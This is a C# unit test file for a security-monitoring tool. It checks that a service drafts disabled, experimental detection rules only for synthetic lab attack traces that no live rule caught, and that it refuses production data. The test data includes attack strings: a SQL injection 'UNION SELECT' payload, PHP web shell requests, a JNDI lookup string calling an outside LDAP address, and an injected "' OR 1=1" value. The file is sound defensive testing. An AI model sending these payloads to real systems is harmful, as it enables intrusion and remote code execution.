// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using Tum.Siem.Domain.Configuration;
using Tum.Siem.Infrastructure.Detection;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;

namespace Tum.Trust.Security.Tests
{
    /// <summary>Purple synthesis drafts rules only for lab traces nothing caught, and stages them disabled.</summary>
    public class PurpleRuleSynthesisTests : IDisposable
    {
        private readonly string _dir = Path.Combine(Path.GetTempPath(), "purple_synth_" + Guid.NewGuid().ToString("N"));
        private readonly SigmaRuleEngine _engine = new();
        private readonly SigmaRuleLoaderService _loader;
        private readonly PurpleRuleSynthesisService _synthesis;

        public PurpleRuleSynthesisTests()
        {
            string rulesDir = Path.Combine(_dir, "rules");
            Directory.CreateDirectory(Path.Combine(rulesDir, "baseline"));
            File.Copy(FindRepoFile(Path.Combine("rules", "baseline", "benign_events.json")), Path.Combine(rulesDir, "baseline", "benign_events.json"));
            _loader = new SigmaRuleLoaderService(_engine, Options.Create(new SiemServerOptions { StorageDirectory = _dir, RulesDirectory = rulesDir }), NullLogger<SigmaRuleLoaderService>.Instance);
            _loader.RegisterFromYaml("""
                title: SQLi Union
                id: live-sqli
                logsource: { product: tumlog, category: webserver }
                detection:
                    selection:
                        PayloadSanitized|contains: 'UNION SELECT'
                    condition: selection
                """);
            _synthesis = new PurpleRuleSynthesisService(_engine, _loader);
        }

        public void Dispose()
        {
            try { Directory.Delete(_dir, true); } catch { }
            GC.SuppressFinalize(this);
        }

        private static TumLogEntry Lab(string eventName, string payload) => new()
        {
            EventName = eventName,
            ClientIp = "198.51.100.10",
            PayloadSanitized = "[SYNTHETIC] " + payload,
            Attributes = new Dictionary<string, string> { ["synthetic"] = "true", ["purple_exercise_id"] = "purple-test" },
        };

        [Fact]
        public void Only_Missed_Event_Types_Get_A_Draft_And_It_Is_Staged_Disabled()
        {
            var result = _synthesis.Synthesize(new[]
            {
                Lab("HTTP.EXPLOIT.SQLI", "GET /?id=1 UNION SELECT a FROM b"),   // caught by the live rule
                Lab("PHP.WEBSHELL.EXEC", "POST /uploads/img.php cmd=id"),
                Lab("PHP.WEBSHELL.EXEC", "POST /uploads/x.php cmd=whoami"),
            });

            Assert.Equal(3, result.TracesReceived);
            Assert.Equal(2, result.TracesMissed);
            var staged = Assert.Single(result.Staged);
            Assert.Equal("PHP.WEBSHELL.EXEC", staged.EventName);
            Assert.Equal(2, staged.Samples);

            var rule = Assert.Single(_engine.GetRules(), r => r.Id == staged.RuleId);
            Assert.False(rule.Enabled);
            Assert.Equal("experimental", rule.Status);
            Assert.Contains(PurpleRuleSynthesisService.SynthesizedTag, rule.Tags);
            Assert.Contains(SigmaRuleLoaderService.AiSuggestedTag, rule.Tags);
        }

        [Fact]
        public void Re_Running_An_Exercise_Neither_Duplicates_Nor_Disables_An_Approved_Rule()
        {
            var traces = new[] { Lab("JAVA.JNDI.LOOKUP", "${jndi:ldap://203.0.113.50/a}") };
            Assert.Single(_synthesis.Synthesize(traces).Staged);

            var first = Assert.Single(_engine.GetRules(), r => r.Title.Contains("JAVA.JNDI.LOOKUP", StringComparison.Ordinal));

            // Still staged: the trace is still missed, but the existing draft is not overwritten.
            var again = _synthesis.Synthesize(traces);
            Assert.Empty(again.Staged);
            Assert.Contains("already exists", Assert.Single(again.Rejected).Reason, StringComparison.Ordinal);

            // Approved: the rule now catches the trace, and a re-run leaves it enabled.
            _loader.SetRuleEnabled(first.Id, true);
            var afterApproval = _synthesis.Synthesize(traces);
            Assert.Equal(0, afterApproval.TracesMissed);
            Assert.True(Assert.Single(_engine.GetRules(), r => r.Id == first.Id).Enabled);
            Assert.Single(_engine.GetRules(), r => r.Title.Contains("JAVA.JNDI.LOOKUP", StringComparison.Ordinal));
        }

        [Fact]
        public void An_Event_Name_A_Draft_Cannot_Use_Is_Rejected_Not_Staged()
        {
            var result = _synthesis.Synthesize(new[] { Lab("bad name' OR 1=1", "x") });
            Assert.Empty(result.Staged);
            Assert.Contains("characters", Assert.Single(result.Rejected).Reason, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Draft_That_Would_Fire_On_Benign_Traffic_Is_Rejected_By_The_Gate()
        {
            // HTTP.REQUEST is everyday traffic in the benign corpus: an event-name draft for it must not be staged.
            var result = _synthesis.Synthesize(new[] { Lab("HTTP.REQUEST", "GET /") });
            Assert.Empty(result.Staged);
            Assert.Contains("dry-run", Assert.Single(result.Rejected).Reason, StringComparison.Ordinal);
        }

        [Fact]
        public void Production_Data_Is_Refused()
        {
            var production = new TumLogEntry { EventName = "PHP.WEBSHELL.EXEC", PayloadSanitized = "POST /uploads/x.php" };
            Assert.Throws<ArgumentException>(() => _synthesis.Synthesize(new[] { production }));
            Assert.Throws<ArgumentException>(() => _synthesis.Synthesize(Array.Empty<TumLogEntry>()));
        }

        private static string FindRepoFile(string relative)
        {
            for (var dir = new DirectoryInfo(AppContext.BaseDirectory); dir != null; dir = dir.Parent)
            {
                string candidate = Path.Combine(dir.FullName, relative);
                if (File.Exists(candidate))
                {
                    return candidate;
                }
            }

            throw new FileNotFoundException(relative);
        }
    }
}
